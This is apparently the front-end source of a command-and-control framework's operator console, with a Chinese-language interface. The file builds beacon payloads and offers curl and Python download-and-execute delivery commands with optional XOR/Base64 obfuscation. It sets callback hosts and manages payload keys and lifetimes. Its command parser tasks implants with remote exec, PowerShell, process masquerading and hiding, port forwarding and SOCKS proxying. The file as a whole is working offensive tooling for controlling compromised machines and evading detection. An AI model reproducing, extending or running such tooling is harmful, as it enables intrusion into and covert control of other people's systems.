  const [maxInstances, setMaxInstances] = useState(3)
  const [name, setName] = useState('注册载荷')
  const [ttlSeconds, setTtlSeconds] = useState(0)
  const [connectHost, setConnectHost] = useState('')
  const [connectPort, setConnectPort] = useState('')
  const [publicBase, setPublicBase] = useState('')
  const [templates, setTemplates] = useState([])
  const [templateId, setTemplateId] = useState('')
  const [templateEditorOpen, setTemplateEditorOpen] = useState(false)
  const [templateDetail, setTemplateDetail] = useState(null)
  const [templateSection, setTemplateSection] = useState('runtime_template')
  const [templateDraft, setTemplateDraft] = useState('')
  const [templateBusy, setTemplateBusy] = useState('')
  const [templateMsg, setTemplateMsg] = useState('')
  const [templateMsgTone, setTemplateMsgTone] = useState('')
  const [opts, setOpts] = useState({ fast_interval: 5, slow_interval: 30, finish_delay: 5, jitter: 0.2, max_concurrent_tasks: 8, fallback_after_seconds: 300 })
  const [generated, setGenerated] = useState(null)
  const [activePayloads, setActivePayloads] = useState([])
  const [payloadPage, setPayloadPage] = useState(1)
  const [payloadPageSize, setPayloadPageSize] = useState(DEFAULT_LIST_PAGE_SIZE)
  const [payloadPageInput, setPayloadPageInput] = useState('1')
  const [lifecycleTtl, setLifecycleTtl] = useState(900)
  const [obfBusy, setObfBusy] = useState('')
  const [lifecycleBusy, setLifecycleBusy] = useState('')
  const [msg, setMsg] = useState('')
  const [dataPlane, setDataPlane] = useState({ status: 'stopped', public_url: '', error: '' })
  const loadDataPlane = useCallback(async () => {
    try { setDataPlane(await action('data_plane.get')) } catch { /* status is also checked by the server */ }
  }, [])
  const loadActive = useCallback(async () => {
    try { setActivePayloads(await action('payload.list') || []) } catch { /* keep previous list on transient errors */ }
  }, [])
  const loadTemplates = useCallback(async () => {
    try {
      const list = await action('payload.template.list') || []
      setTemplates(list)
      setTemplateId(prev => (prev && list.some(item => item.id === prev)) ? prev : (list[0]?.id || ''))
    } catch { /* template list falls back to server default */ }
  }, [])
  useEffect(() => {
    if (!paneActive) return undefined
    loadDataPlane()
    loadActive()
    loadTemplates()
    const id = setInterval(() => { if (isDocumentVisible()) { loadDataPlane(); loadActive() } }, 8000)
    return () => clearInterval(id)
  }, [paneActive, loadDataPlane, loadActive, loadTemplates])
  useEffect(() => { if (!listenerId && listeners[0]) setListenerId(listeners[0].id) }, [listeners, listenerId])
  const payloadPageCount = Math.max(1, Math.ceil(activePayloads.length / payloadPageSize))
  const payloadCurrentPage = Math.min(Math.max(1, payloadPage), payloadPageCount)
  const pagedActivePayloads = activePayloads.slice((payloadCurrentPage - 1) * payloadPageSize, payloadCurrentPage * payloadPageSize)
  const jumpPayloadPage = (value) => {
    const parsed = Math.floor(Number(value))
    if (!Number.isFinite(parsed)) return
    setPayloadPage(Math.min(Math.max(1, parsed), payloadPageCount))
  }
  useEffect(() => { setPayloadPage(1) }, [payloadPageSize])
  useEffect(() => { if (payloadPage !== payloadCurrentPage) setPayloadPage(payloadCurrentPage) }, [payloadPage, payloadCurrentPage])
  useEffect(() => { setPayloadPageInput(String(payloadCurrentPage)) }, [payloadCurrentPage])
  const typeLabel = (value) => value === 'registration' ? '注册载荷' : value === 'onetime' ? '一次性载荷' : '阶段二载荷'
  const formatExpiry = (value) => Number(value || 0) > 0 ? new Date(Number(value) * 1000).toLocaleString() : '无限'
  const chooseType = (value) => {
    setPayloadType(value)
    setName(typeLabel(value))
  }
  const generate = async (e) => {
    e.preventDefault()
    if (dataPlane.status !== 'listening') { setMsg('数据面监听服务未开启，请先在文件管理最下方开启监听'); return }
    setLifecycleBusy('generate'); setMsg('')
    try {
      const effectivePublicUrl = publicBase.trim() || dataPlane.public_url || `http://${window.location.hostname}:${dataPlane.port || 61325}`
      const base = {
        name,
        ttl_seconds: Number(ttlSeconds || 0),
        public_host: connectHost.trim(),
        public_port: connectPort.trim(),
        public_url: effectivePublicUrl,
        template_id: templateId,
        ...opts,
      }
      let p
      if (payloadType === 'registration') p = await action('payload.generate_registration', { ...base, listener_id: listenerId, max_instances: Number(maxInstances || 3) })
      else p = await action('payload.generate_onetime', { ...base, listener_id: listenerId })
      setGenerated(p)
      setMsg(payloadType === 'registration' ? '注册载荷已生成；目标首次运行会进行身份注册、探针校验和上线。' : '一次性载荷已生成；固定身份，单次领取正式载荷，同身份存活时后续进程自动退出。')
      await loadActive()
    } catch (err) { setMsg(err.message) } finally { setLifecycleBusy('') }
  }
  const toggleObfuscation = async (method) => {
    if (!generated || obfBusy) return
    const currentlyEnabled = !!generated.obfuscated_methods?.[method]
    setObfBusy(method); setMsg('')
    try {
      const updated = await action('payload.obfuscate', { payload_id: generated.id, method, enabled: !currentlyEnabled })
      setGenerated(updated)
      await loadActive()
      const labels = { direct_echo: '直接 Echo', short_downloader: '短 Python 下载器', curl: 'Curl 下载执行' }
      setMsg(`${labels[method] || method}：${!currentlyEnabled ? '已开启独立混淆模式' : '已恢复原始命令'}`)
    } catch (err) { setMsg(err.message) } finally { setObfBusy('') }
  }
  const showPayload = async (item) => {
    try { setGenerated(await action('payload.show', { payload_id: item.id })) } catch { setGenerated(item) }
  }
  const rotateCurrent = async (payloadId = generated?.id) => {
    if (!payloadId || lifecycleBusy) return
    if (typeof window !== 'undefined' && !window.confirm('确认轮换该载荷的密钥与投递命令？已下载的旧载荷需要重新下载。')) return
    setLifecycleBusy('rotate'); setMsg('')
    try {
      const updated = await action('payload.rotate', { payload_id: payloadId })
      setGenerated(updated)
      await loadActive()
      setMsg('载荷已轮换：DH 与投递命令已刷新，旧载荷副本需重新下载；一次性载荷保持固定 beacon_id/token。')
    } catch (err) { setMsg(err.message) } finally { setLifecycleBusy('') }
  }
  const applyTtlCurrent = async (payloadId = generated?.id) => {
    if (!payloadId || lifecycleBusy) return
    setLifecycleBusy('ttl'); setMsg('')
    try {
      const updated = await action('payload.ttl', { payload_id: payloadId, ttl_seconds: Number(lifecycleTtl || 0) })
      setGenerated(prev => prev && prev.id === payloadId ? { ...prev, ...updated } : prev)
      await loadActive()
      setMsg(`Payload TTL 已更新为 ${Number(lifecycleTtl || 0) > 0 ? `${lifecycleTtl} 秒` : '无限'}。`)
    } catch (err) { setMsg(err.message) } finally { setLifecycleBusy('') }
  }
  const revokeCurrent = async (payloadId = generated?.id) => {
    if (!payloadId || lifecycleBusy) return
    if (typeof window !== 'undefined' && !window.confirm('确认撤销该载荷？撤销后 /p 下载与 Beacon poll 立即失效。')) return
    setLifecycleBusy('revoke'); setMsg('')
    try {
      await action('payload.revoke', { payload_id: payloadId })
      if (generated?.id === payloadId) setGenerated(null)
      await loadActive()
      setMsg('载荷已撤销，关联载荷/部署/下载记录已同步失效。')
    } catch (err) { setMsg(err.message) } finally { setLifecycleBusy('') }
  }
  const handleTemplateEditorChange = useCallback((value) => {
    setTemplateDraft(value)
    setTemplateDetail(prev => prev ? { ...prev, [templateSection]: value } : prev)
  }, [templateSection])
  const templateSections = [
    { key: 'runtime_template', label: '载荷运行模板（阶段二）' },
    { key: 'bootstrap_template', label: '注册引导模板' },
    { key: 'onetime_template', label: '一次性引导模板' },
    { key: 'task_prelude', label: '任务下发兼容头' },
  ]
  const openTemplateEditor = async (targetId = templateId) => {
    if (!targetId) { setMsg('请先选择载荷生成模板'); return }
    setTemplateBusy('load'); setTemplateMsg(''); setTemplateMsgTone('')
    try {
      const detail = await action('payload.template.get', { template_id: targetId })
      setTemplateDetail(detail)
      setTemplateSection('runtime_template')
      setTemplateDraft(detail.runtime_template || '')
      setTemplateEditorOpen(true)
    } catch (err) { setMsg(err.message) } finally { setTemplateBusy('') }
  }
  const changeTemplateSection = (section) => {
    if (!templateDetail) return
    const nextDetail = { ...templateDetail, [templateSection]: templateDraft }
    setTemplateDetail(nextDetail)
    setTemplateSection(section)
    setTemplateDraft(nextDetail[section] || '')
    setTemplateMsg(''); setTemplateMsgTone('')
  }
  const saveTemplate = async () => {
    if (!templateDetail || templateBusy) return
    setTemplateBusy('save'); setTemplateMsg(''); setTemplateMsgTone('')
    try {
      const patch = { [templateSection]: templateDraft }
      const updated = await action('payload.template.save', { template_id: templateDetail.id, ...patch })
      setTemplateDetail(updated)
      setTemplateDraft(updated[templateSection] || '')
      setTemplateMsgTone('success')
      setTemplateMsg('模板已保存；之后生成并绑定该模板的 Beacon 会使用此版本下发源和任务兼容代码。')
      await loadTemplates()
    } catch (err) { setTemplateMsgTone('error'); setTemplateMsg(err.message) } finally { setTemplateBusy('') }
  }
  const resetTemplatePreset = async (targetId = templateId, fromModal = false) => {
    if (!targetId || templateBusy) return
    if (typeof window !== 'undefined' && !window.confirm('确认还原为预设模板？当前模板的编辑内容将被覆盖。')) return
    setTemplateBusy('reset'); setTemplateMsg(''); setTemplateMsgTone('')
    try {
      const updated = await action('payload.template.reset', { template_id: targetId })
      await loadTemplates()
      if (fromModal) {
        setTemplateDetail(updated)
        setTemplateDraft(updated[templateSection] || '')
        setTemplateMsgTone('success'); setTemplateMsg('已还原为内置预设模板。')
      } else {
        setMsg(`模板「${updated.name}」已还原为预设内容。`)
      }
    } catch (err) {
      if (fromModal) { setTemplateMsgTone('error'); setTemplateMsg(err.message) } else { setMsg(err.message) }
    } finally { setTemplateBusy('') }
  }
  const copyTemplate = async () => {
    if (!templateDetail || templateBusy) return
    const copyName = typeof window !== 'undefined' ? window.prompt('自定义模板名称', `${templateDetail.name} 副本`) : ''
    if (!copyName || !copyName.trim()) return
    setTemplateBusy('copy'); setTemplateMsg(''); setTemplateMsgTone('')
    try {
      const current = { ...templateDetail, [templateSection]: templateDraft }
      const created = await action('payload.template.create', { name: copyName.trim(), base_id: templateDetail.id, profile: templateDetail.profile })
      const saved = await action('payload.template.save', {
        template_id: created.id,
        runtime_template: current.runtime_template || '',
        bootstrap_template: current.bootstrap_template || '',
        onetime_template: current.onetime_template || '',
        task_prelude: current.task_prelude || '',
      })
      setTemplateDetail(saved); setTemplateDraft(saved[templateSection] || ''); setTemplateId(saved.id)
      setTemplateMsgTone('success'); setTemplateMsg('已保存为自定义模板并选中，可在生成载荷时直接使用。')
      await loadTemplates()
    } catch (err) { setTemplateMsgTone('error'); setTemplateMsg(err.message) } finally { setTemplateBusy('') }
  }
  const body = <><div className="two-col narrow-left">
    <Panel title="生成载荷" eyebrow="BUILD">
      <form className="form" onSubmit={generate}>
        <label>载荷类型<select value={payloadType} onChange={e => chooseType(e.target.value)}><option value="registration">注册载荷（动态身份）</option><option value="onetime">一次性载荷（固定身份、单实例保活）</option></select></label>
        <label>正式载荷监听器<select value={listenerId} onChange={e => setListenerId(e.target.value)}>{listeners.map(l => <option value={l.id} key={l.id}>{l.protocol} / {l.public_host}:{l.port}</option>)}</select></label>
        <label>载荷生成模板<select value={templateId} onChange={e => setTemplateId(e.target.value)}>{templates.map(t => <option value={t.id} key={t.id}>{t.name} · {t.profile_label}{t.customized ? ' · 已自定义' : ''}</option>)}</select></label>
        <div className="payload-template-row">
          <button type="button" className="ghost" onClick={() => openTemplateEditor(templateId)} disabled={!!templateBusy}>{templateBusy === 'load' ? '载入中…' : '查看 / 编辑模板'}</button>
          <button type="button" className="ghost" onClick={() => resetTemplatePreset(templateId, false)} disabled={!!templateBusy || !templateId}>还原预设模板</button>
          <span className="hint">模板决定载荷源码和 Beacon 回连后的任务下发语法；可先编辑修正模板 Bug，再生成载荷。</span>
        </div>
        {payloadType === 'registration' && <><label>最多注册实例数<input type="number" min="1" max="4294967295" value={maxInstances} onChange={e => setMaxInstances(e.target.value)} /></label><div className="hint">填写 1 到 4294967295 的正整数，不再提供无限注册选项。</div></>}
        <label>名称<input value={name} onChange={e => setName(e.target.value)} /></label>
        <label>Payload 有效期(秒，0=无限)<input type="number" min="0" value={ttlSeconds} onChange={e => setTtlSeconds(e.target.value)} /></label>
        <label>回连地址（IP / 域名 / URL，可带端口；留空使用监听器）<input value={connectHost} onChange={e => setConnectHost(e.target.value)} placeholder="例如 192.168.1.10:8080、c2.example.com:443 或 http://192.168.1.10:8080/custom/poll" /></label>
        <label>回连端口（可选，留空使用监听器或地址内端口）<input type="number" min="1" max="65535" value={connectPort} onChange={e => setConnectPort(e.target.value)} placeholder="例如 8080" /></label>
        <label>载荷数据面下载 URL（可选，支持端口；留空使用数据面地址）<input value={publicBase} onChange={e => setPublicBase(e.target.value)} placeholder={dataPlane.public_url || 'http://192.168.1.10:61325'} /></label>
        <div className="hint">回连地址支持 <code>192.168.1.10:8080</code>、<code>[IPv6]:端口</code> 以及完整 URL。填写 URL 时会同时覆盖协议、主机、端口和 HTTP 路径，例如 <code>http://192.168.1.10:8080/agent/poll</code>；即使与监听器配置不同，也会按此目标生成 Beacon。</div>
        <div className="payload-options">
          <label>快速回连(s)<input type="number" step="0.5" value={opts.fast_interval} onChange={e => setOpts({ ...opts, fast_interval: e.target.value })} /></label>
          <label>缓慢回连(s)<input type="number" step="1" value={opts.slow_interval} onChange={e => setOpts({ ...opts, slow_interval: e.target.value })} title="空闲时的最大回连间隔，也决定任务最长等待时间" /></label>
          <label>聚合窗口(s)<input type="number" step="0.5" value={opts.finish_delay} onChange={e => setOpts({ ...opts, finish_delay: e.target.value })} /></label>
          <label>抖动比例<input type="number" step="0.05" min="0" max="0.9" value={opts.jitter} onChange={e => setOpts({ ...opts, jitter: e.target.value })} /></label>
          <label>最大并发<input type="number" step="1" min="1" max="64" value={opts.max_concurrent_tasks} onChange={e => setOpts({ ...opts, max_concurrent_tasks: e.target.value })} /></label>
          <label title="升级协议后持续断联超过该时间，自动回退到升级前的协议">断联回退(s)<input type="number" step="1" min="5" value={opts.fallback_after_seconds} onChange={e => setOpts({ ...opts, fallback_after_seconds: e.target.value })} /></label>
        </div>
        <div className={`hint ${dataPlane.status === 'listening' ? '' : 'warn'}`}>数据面：{String(dataPlane.status || 'stopped').toUpperCase()}{dataPlane.public_url ? ` · ${dataPlane.public_url}` : ''}。载荷下载 /p、文件上传 /u、文件下载 /d 共用此端口；未开启时不能生成载荷。</div>
        <button className="primary" disabled={!listenerId || dataPlane.status !== 'listening' || !!lifecycleBusy}>{lifecycleBusy === 'generate' ? '生成中…' : `生成${typeLabel(payloadType)}`}</button>
      </form>
    </Panel>
    <Panel title={generated ? generated.name : '投递方式'} eyebrow="DELIVERY">
      {!generated ? <div className="empty">生成载荷或点击下方活动载荷后可在此查看投递命令、轮换、更新 TTL 与撤销。</div> : <div className="delivery">
        <div className="meta-grid"><div><span>Payload ID</span><code>{generated.id}</code></div><div><span>Beacon</span><code>{generated.beacon_id || '—'}</code></div><div><span>协议</span><strong>{generated.protocol}</strong></div><div><span>回连目标</span><strong>{generated.callback_target || `${generated.host || '—'}:${generated.port || '—'}`}</strong></div><div><span>Python 模板</span><strong>{generated.python_template_name || generated.python_template_id || '最新 Python 3 模板'}{generated.python_profile ? ` (${generated.python_profile})` : ''}</strong></div><div><span>过期时间</span><strong>{formatExpiry(generated.expires_at)}</strong></div><div><span>大小</span><strong>{generated.size} B</strong></div><div><span>混淆状态</span><strong>已混淆 {Object.values(generated.obfuscated_methods || {}).filter(Boolean).length}/3 种投递</strong></div><div><span>下载</span><a className="link" href={generated.download_url}>payload.py</a></div><div><span>快端 / 慢端</span><strong>{generated.settings?.fast_interval}s / {generated.settings?.slow_interval}s</strong></div><div><span>抖动 / 聚合</span><strong>{generated.settings?.jitter} / {generated.settings?.finish_delay}s</strong></div><div><span>最大并发</span><strong>{generated.settings?.max_concurrent_tasks}</strong></div></div>
        <div className="form payload-lifecycle-row">
          <label>新 TTL(秒，0=无限)<input type="number" min="0" value={lifecycleTtl} onChange={e => setLifecycleTtl(e.target.value)} /></label>
          <div className="quick-buttons"><button className="ghost" onClick={() => applyTtlCurrent(generated.id)} disabled={!!lifecycleBusy}>{lifecycleBusy === 'ttl' ? '应用中…' : '更新 TTL'}</button><button className="ghost" onClick={() => rotateCurrent(generated.id)} disabled={!!lifecycleBusy}>{lifecycleBusy === 'rotate' ? '轮换中…' : '轮换密钥/投递'}</button><button className="ghost danger" onClick={() => revokeCurrent(generated.id)} disabled={!!lifecycleBusy}>{lifecycleBusy === 'revoke' ? '撤销中…' : '撤销载荷'}</button></div>
        </div>
        {['direct_echo', 'short_downloader', 'curl'].map(k => { const rowObf = !!generated.obfuscated_methods?.[k]; return <div className={`delivery-box ${rowObf ? 'obfuscated' : ''}`} key={k}><div className="subhead"><span>{k === 'direct_echo' ? '直接 Echo' : k === 'curl' ? 'Curl 下载执行' : '短 Python 下载器'}</span><div className="quick-buttons"><button className={rowObf ? 'link danger' : 'link'} onClick={() => toggleObfuscation(k)} disabled={!!obfBusy} title="只对当前投递方式切换随机 XOR + zlib + Base64 混淆，不影响另外两种投递命令">{obfBusy === k ? '处理中…' : rowObf ? '关闭混淆' : '混淆模式'}</button><CopyButton text={generated.methods?.[k] || ''}>复制命令</CopyButton></div></div><pre>{generated.methods?.[k]}</pre></div> })}
      </div>}
    </Panel>
  </div>
  <div className="file-section-gap" />
  <Panel title="活动载荷" eyebrow={`ACTIVE PAYLOADS / ${activePayloads.length}`} right={<button className="ghost" onClick={loadActive}>刷新</button>}>
    <div className="payload-active-list">
      {pagedActivePayloads.map(item => <div className="payload-active-row" key={`${item.id}:${item.token || ''}`}>
        <div><strong>{item.name || '未命名载荷'}</strong><small>{typeLabel(item.payload_type || 'stage2')} · {item.protocol || '—'} · {item.callback_target || `${item.host || '—'}:${item.port || '—'}`} · 模板 {item.python_template_name || item.python_template_id || '最新 Python 3'} · {item.id}</small></div>
        <code>{String(item.token || '').slice(0, 10)}{item.token ? '…' : ''}</code>
        <span className="micro">TTL: {formatExpiry(item.expires_at)}</span>
        <div className="quick-buttons"><button className="link" onClick={() => showPayload(item)}>查看</button><button className="link" onClick={() => rotateCurrent(item.id)} disabled={!!lifecycleBusy}>轮换</button><button className="link danger" onClick={() => revokeCurrent(item.id)} disabled={!!lifecycleBusy}>撤销</button></div>
      </div>)}
      {!activePayloads.length && <div className="empty">当前没有活动载荷。注册载荷和一次性载荷都会出现在这里；重启服务或撤销/过期后会清空。</div>}
    </div>
    <ListPagination
      className="payload-pagination"
      currentPage={payloadCurrentPage}
      pageCount={payloadPageCount}
      pageSize={payloadPageSize}
      onPageSizeChange={setPayloadPageSize}
      pageInput={payloadPageInput}
      onPageInputChange={setPayloadPageInput}
      onJump={jumpPayloadPage}
      onPageChange={setPayloadPage}
      summary={<>第 <strong>{payloadCurrentPage}</strong> / {payloadPageCount} 页 · 共 {activePayloads.length} 条 · 本页 {pagedActivePayloads.length} 条</>}
    />
  </Panel>
  </>
  const templateModal = (templateEditorOpen && templateDetail) ? (<div className="modal-back" onClick={() => { if (!templateBusy) setTemplateEditorOpen(false) }}>
    <div className="modal payload-template-modal" onClick={e => e.stopPropagation()}>
      <div className="modal-head">
        <div>
          <div className="eyebrow">PAYLOAD TEMPLATE / {templateDetail.profile_label || templateDetail.profile}</div>
          <h2>{templateDetail.name}</h2>
          <p className="micro">{templateDetail.id} · {templateDetail.builtin ? (templateDetail.customized ? '内置预设（已自定义）' : '内置预设') : '自定义模板'} · 最低 Python {templateDetail.min_version || '—'} · 修改保存后用于后续生成及绑定 Beacon 的任务下发</p>
        </div>
        <button className="ghost" onClick={() => setTemplateEditorOpen(false)} disabled={!!templateBusy}>关闭</button>
      </div>
      <div className="payload-template-tabs">
        {templateSections.map(section => <button key={section.key} type="button" className={templateSection === section.key ? 'active' : ''} onClick={() => changeTemplateSection(section.key)}>{section.label}</button>)}
      </div>
      <div className="payload-template-body">
        <div className="hint">
          {templateSection === 'runtime_template' && '阶段二载荷运行模板：需保留 CONFIG = __CONFIG_JSON__ 与 # __TRANSPORT_CODE__ 占位符；生成时会自动拼接 crypto、加密配置和协议传输代码。'}
          {templateSection === 'bootstrap_template' && '注册载荷引导模板：需保留 CONFIG = __ONBOARD_CONFIG__ 与 # __ONBOARD_TRANSPORT_CODE__ 占位符。'}
          {templateSection === 'onetime_template' && '一次性载荷引导模板：需保留 CONFIG = __ONETIME_CONFIG__ 与 # __ONBOARD_TRANSPORT_CODE__ 占位符。'}
          {templateSection === 'task_prelude' && '任务下发兼容头：每次向绑定此模板的 Beacon 下发插件/脚本时自动加在源码最前面；可修正旧 Python 的兼容层。'}
        </div>
        <PythonEditor className="payload-template-editor" value={templateDraft} onChange={handleTemplateEditorChange} height="56vh" />
        {templateMsg && <div className={`banner ${templateMsgTone}`}>{templateMsg}</div>}
      </div>
      <div className="modal-actions payload-template-actions">
        <button type="button" className="ghost" onClick={copyTemplate} disabled={!!templateBusy}>另存为自定义模板</button>
        <span className="micro dim">提示：修改预设后可随时点击「还原预设」恢复内置内容；自定义模板也可还原到其基础预设。</span>
        <div className="quick-buttons">
          <button type="button" className="ghost" onClick={() => resetTemplatePreset(templateDetail.id, true)} disabled={!!templateBusy}>{templateBusy === 'reset' ? '还原中…' : '还原预设'}</button>
          <button type="button" className="primary" onClick={saveTemplate} disabled={!!templateBusy}>{templateBusy === 'save' ? '保存中…' : '保存模板'}</button>
        </div>
      </div>
    </div>
  </div>) : null
  const content = <>{body}{templateModal}</>
  if (embedded) return <section className="overview-module"><div className="overview-module-head"><div><div className="eyebrow">PAYLOAD WORKSHOP</div><h2>载荷工坊</h2></div></div>{msg && <Banner text={msg} />}{content}</section>
  return <div className="page"><header className="page-head"><div><div className="eyebrow">PAYLOAD WORKSHOP</div><h1>载荷工坊</h1><p>支持回连 IP/URL 与端口覆盖、可编辑 Python 兼容模板、注册/一次性载荷生成、活动列表、查看、轮换、TTL 与撤销。</p></div></header>{msg && <Banner text={msg} />}{content}</div>
}

function unwrapQuotedValue(value) {
  let text = String(value ?? '').trim()
  if (text.length >= 2) {
    const first = text[0]
    const last = text[text.length - 1]
    if ((first === "'" && last === "'") || (first === '"' && last === '"') || (first === '`' && last === '`')) {
      text = text.slice(1, -1).trim()
    }
  }
  return text
}

function parseCommandLine(line) {
  const tokens = []
  let buf = ''
  let quote = null
  let escaped = false
  let started = false
  for (let i = 0; i < line.length; i++) {
    const ch = line[i]
    if (quote === '`') {
      if (ch === '`') { quote = null; started = true } else { buf += ch }
      continue
    }
    if (escaped) { buf += ch; escaped = false; started = true; continue }
    if (ch === '\\' && quote !== "'") {
      if (quote === '"') { buf += ch; started = true; continue }
      const next = line[i + 1] || ''
      if (next && !/\s|["'`]/.test(next)) { buf += ch; started = true; continue }
      escaped = true; started = true; continue
    }
    if (quote) {
      if (ch === quote) { quote = null; started = true } else { buf += ch }
      continue
    }
    if (ch === "'" || ch === '"') { quote = ch; started = true; continue }
    if (ch === '`') { quote = '`'; started = true; continue }
    if (/\s/.test(ch)) {
      if (started) { tokens.push(buf); buf = ''; started = false }
      continue
    }
    buf += ch; started = true
  }
  if (escaped) buf += '\\'
  if (started) tokens.push(buf)
  const firstSpace = line.search(/\s/)
  let rawRest = firstSpace >= 0 ? line.slice(firstSpace + 1) : ''
  rawRest = rawRest.replace(/^\s*`([\s\S]*)`\s*$/, '$1')
  return { tokens, rawRest }
}

function parseCurlArgs(rest) {
  const args = { headers: [], data: [] }
  const urls = []
  const unknown = []
  const listKeys = new Set(['headers', 'data'])
  const numberKeys = new Set(['connect_timeout', 'max_time', 'max_redirects', 'max_bytes'])
  const setValue = (key, value) => {
    if (listKeys.has(key)) args[key].push(String(value))
    else if (numberKeys.has(key)) {
      const numeric = Number(value)
      if (Number.isFinite(numeric)) args[key] = numeric
    } else args[key] = String(value)
  }
  const shortValue = { o: 'output', T: 'upload_file', X: 'request', H: 'headers', d: 'data', u: 'user', A: 'user_agent', e: 'referer', m: 'max_time' }
  const shortBool = { O: 'remote_name', G: 'get', I: 'head', i: 'include_headers', L: 'follow', k: 'insecure', s: 'silent', f: 'fail', v: 'verbose', S: 'show_error' }
  const longValue = {
    '--output': 'output', '--upload-file': 'upload_file', '--request': 'request',
    '--header': 'headers', '--data': 'data', '--data-raw': 'data', '--data-binary': 'data',
    '--data-urlencode': 'data', '--url': 'url', '--user': 'user', '--user-agent': 'user_agent',
    '--referer': 'referer', '--max-time': 'max_time', '--connect-timeout': 'connect_timeout',
    '--max-redirs': 'max_redirects', '--cacert': 'cacert', '--max-bytes': 'max_bytes',
  }
  const longBool = {
    '--remote-name': 'remote_name', '--get': 'get', '--head': 'head',
    '--include': 'include_headers', '--location': 'follow', '--insecure': 'insecure',
    '--silent': 'silent', '--fail': 'fail', '--verbose': 'verbose',
  }
  for (let i = 0; i < rest.length; i += 1) {
    const token = rest[i]
    if (!token) continue
    if (token === '--') { urls.push(...rest.slice(i + 1)); break }
    if (token.startsWith('--')) {
      const equals = token.indexOf('=')
      const name = (equals >= 0 ? token.slice(0, equals) : token).toLowerCase()
      let value = equals >= 0 ? token.slice(equals + 1) : undefined
      if (longBool[name]) { args[longBool[name]] = true; continue }
      if (longValue[name]) {
        if (value === undefined) value = rest[++i]
        if (value === undefined) { unknown.push(name); continue }
        setValue(longValue[name], value)
        continue
      }
      unknown.push(name)
      continue
    }
    if (token.startsWith('-') && token.length > 1) {
      const chars = token.slice(1)
      let pos = 0
      while (pos < chars.length) {
        const ch = chars[pos]
        pos += 1
        if (shortBool[ch]) { args[shortBool[ch]] = true; continue }
        if (shortValue[ch]) {
          let value = chars.slice(pos)
          pos = chars.length
          if (value === '') {
            value = rest[++i]
            if (value === undefined) { unknown.push('-' + ch); break }
          }
          setValue(shortValue[ch], value)
          break
        }
        unknown.push('-' + ch)
      }
      continue
    }
    urls.push(token)
  }
  if (urls.length) args.url = urls[0]
  if (!args.headers.length) delete args.headers
  if (!args.data.length) delete args.data
  if (unknown.length) args.unknown = Array.from(new Set(unknown))
  return args
}

function commandArgs(cmdline, defaultPath) {
  const { tokens, rawRest } = parseCommandLine(cmdline)
  const cmd = tokens[0] || ''
  const rest = tokens.slice(1)
  const args = {}
  if (['curl', 'lcurl', 'wcurl'].includes(cmd.toLowerCase())) {
    return { cmd: 'curl', args: parseCurlArgs(rest) }
  }
  if (cmd === 'lexec' || cmd === 'exec' || cmd === 'powershell') {
    args.command = rawRest
    return { cmd, args }
  }
  if (cmd === 'python' || cmd === 'lpython' || cmd === 'wpython') {
    args.code = rawRest
    return { cmd, args }
  }
  if (cmd === 'tasks' || cmd === 'ltasks' || cmd === 'wtasks') {
    return { cmd, args }
  }
  if (['upgrade', 'lupgrade', 'wupgrade'].includes(cmd)) {
    for (let i = 0; i < rest.length; i++) {
      const token = rest[i]
      if (!token.startsWith('--')) continue
      const [rawKey, inline] = token.slice(2).split('=', 2)
      const key = ['url', 'host', 'port', 'protocol', 'key', 'token'].includes(rawKey) ? rawKey : ''
      if (!key) continue
      let value = inline
      if (value === undefined) value = rest[++i]
      if (value !== undefined) args[key] = key === 'port' ? Number(value) : value
    }
    return { cmd, args }
  }
  if (['masquerade', 'lmasquerade', 'wmasquerade', 'processhide', 'lprocesshide', 'wprocesshide'].includes(cmd)) {
    args.new_name = unwrapQuotedValue(rawRest)
    return { cmd, args }
  }
  if (cmd === 'fork' || cmd === 'lfork' || cmd === 'wfork') {
    return { cmd, args }
  }
  if (cmd === 'killbeacon' || cmd === 'lkillbeacon' || cmd === 'wkillbeacon') {
    return { cmd, args }
  }
  if (['settings', 'lsettings', 'wsettings'].includes(cmd)) {
    const flags = { min: 'fast_interval', fast: 'fast_interval', max: 'slow_interval', slow: 'slow_interval', current: 'current_interval', jitter: 'jitter', finish: 'finish_delay', aggregate: 'finish_delay', concurrency: 'max_concurrent_tasks', workers: 'max_concurrent_tasks' }
    for (let i = 0; i < rest.length; i++) {
      const token = rest[i]
      if (!token.startsWith('--')) continue
      const [rawKey, inline] = token.slice(2).split('=', 2)
      const key = flags[rawKey]
      if (!key) continue
      let value = inline
      if (value === undefined) {
        const candidate = rest[++i]
        if (candidate === undefined || candidate.startsWith('--')) { i -= 1; continue }
        value = candidate
      }
      const numeric = Number(value)
      if (Number.isFinite(numeric)) args[key] = numeric
    }
    return { cmd, args }
  }
  if (cmd === 'portfwd' || cmd === 'lportfwd' || cmd === 'wportfwd') {
    if (['list', 'status', 'stop'].includes(String(rest[0] || '').toLowerCase())) {
      args.op = String(rest[0]).toLowerCase()
      args.forward_id = rest[1] || ''
      return { cmd, args }
    }
    const positional = []
    for (let i = 0; i < rest.length; i += 1) {
      const token = rest[i]
      if (token === '--port' || token === '--listen-port') args.port = Number(rest[++i] || 0)
      else if (token === '--target' || token === '--url' || token === '--remote') args.target = rest[++i] || ''
      else if (token === '--listen-host') args.listen_host = rest[++i] || '0.0.0.0'
      else if (token === '--op') args.op = String(rest[++i] || 'start').toLowerCase()
      else if (token === '--id' || token === '--forward-id') args.forward_id = rest[++i] || ''
      else if (!token.startsWith('--')) positional.push(token)
    }
    if (args.port === undefined && positional[0] !== undefined) args.port = Number(positional[0])
    if (args.target === undefined && positional[1] !== undefined) args.target = positional[1]
    return { cmd, args }
  }
  if (cmd === 'socksd' || cmd === 'lsocksd' || cmd === 'wsocksd') {
    const sub = String(rest[0] || 'start').toLowerCase()
    if (['list', 'status'].includes(sub)) {
      args.op = sub
      return { cmd, args }
    }
    if (sub === 'stop') {
      args.op = 'stop'
      args.server_id = rest[1] || ''
      return { cmd, args }
    }
    args.op = 'start'
    const positional = []
    for (let i = 0; i < rest.length; i += 1) {
      const token = rest[i]
      if (token === '--port') args.port = Number(rest[++i] || 0)
      else if (token === '--listen-host') args.listen_host = rest[++i] || '0.0.0.0'
      else if (token === '--username') args.username = rest[++i] || ''
      else if (token === '--password') args.password = rest[++i] || ''
      else if (token === '--max-connections') args.max_connections = Number(rest[++i] || 256)
      else if (!token.startsWith('--')) positional.push(token)
    }
    if (args.port === undefined && positional[0] !== undefined) args.port = Number(positional[0])
    if (args.username === undefined && positional[1] !== undefined) args.username = positional[1]
    if (args.password === undefined && positional[2] !== undefined) args.password = positional[2]
    return { cmd, args }
  }
